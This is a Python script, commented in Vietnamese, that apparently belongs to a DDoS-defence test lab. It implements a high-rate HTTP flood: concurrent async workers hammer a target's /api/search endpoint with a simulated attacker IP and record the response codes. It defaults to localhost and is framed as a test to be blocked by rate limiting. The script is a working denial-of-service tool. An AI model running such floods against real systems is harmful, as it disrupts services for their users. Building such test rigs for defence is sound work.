"""
Kịch bản 1 (3.2.1): Tấn công ngập lụt HTTP cường độ cao (High-Rate HTTP Flood).
Đặc trưng: 1 nguồn IP (10.0.66.66) bắn hàng loạt yêu cầu song song vào /api/search
với tốc độ cao -> làm nghẽn Origin khi chưa có bảo vệ, nhưng sẽ bị Phòng ngự 1 (L1) chặn gọn bằng 429/Cache.
"""
import argparse
import asyncio
import random
import time
from collections import Counter

import httpx

KEYWORDS = ["Laptop", "Samsung", "Router", "SSD", "Gaming", "Apple", "Cisco", "RAM", "Man hinh", "Dell"]


async def run_attack_s1(
    target_url: str,
    duration: int,
    concurrency: int = 60,
    attacker_ip: str = "10.0.66.66",
) -> dict:
    status_counts: Counter = Counter()
    end_time = time.monotonic() + duration
    stop_event = asyncio.Event()

    async with httpx.AsyncClient(
        limits=httpx.Limits(max_connections=concurrency + 20, max_keepalive_connections=concurrency),
        timeout=httpx.Timeout(5.0),
    ) as client:

        async def worker():
            rng = random.Random()
            while not stop_event.is_set() and time.monotonic() < end_time:
                kw = rng.choice(KEYWORDS)
                url = f"{target_url.rstrip('/')}/api/search?q={kw}&sort=relevance"
                try:
                    resp = await client.get(url, headers={"X-Simulated-IP": attacker_ip})
                    status_counts[str(resp.status_code)] += 1
                except httpx.TimeoutException:
                    status_counts["timeout"] += 1
                except httpx.RequestError:
                    status_counts["error"] += 1

        tasks = [asyncio.create_task(worker()) for _ in range(concurrency)]
        await asyncio.sleep(duration)
        stop_event.set()
        await asyncio.gather(*tasks, return_exceptions=True)

    total = sum(status_counts.values())
    return {
        "scenario": "S1_HTTP_Flood",
        "duration_sec": duration,
        "concurrency": concurrency,
        "attacker_ip": attacker_ip,
        "total_sent": total,
        "attack_rps": round(total / max(1, duration), 2),
        "status_counts": dict(status_counts),
    }


def main():
    parser = argparse.ArgumentParser(description="Kich ban 1 - High-Rate HTTP Flood")
    parser.add_argument("--target", default="http://127.0.0.1:8080")
    parser.add_argument("--duration", type=int, default=20)
    parser.add_argument("--concurrency", type=int, default=60)
    parser.add_argument("--ip", default="10.0.66.66")
    args = parser.parse_args()

    print(f"[ATTACK S1] HTTP Flood -> {args.target}/api/search | IP={args.ip} | C={args.concurrency} | T={args.duration}s")
    res = asyncio.run(run_attack_s1(args.target, args.duration, args.concurrency, args.ip))
    print(f"[ATTACK S1] Hoan tat: Tong={res['total_sent']} req | {res['attack_rps']} req/s | Status={res['status_counts']}")


if __name__ == "__main__":
    main()
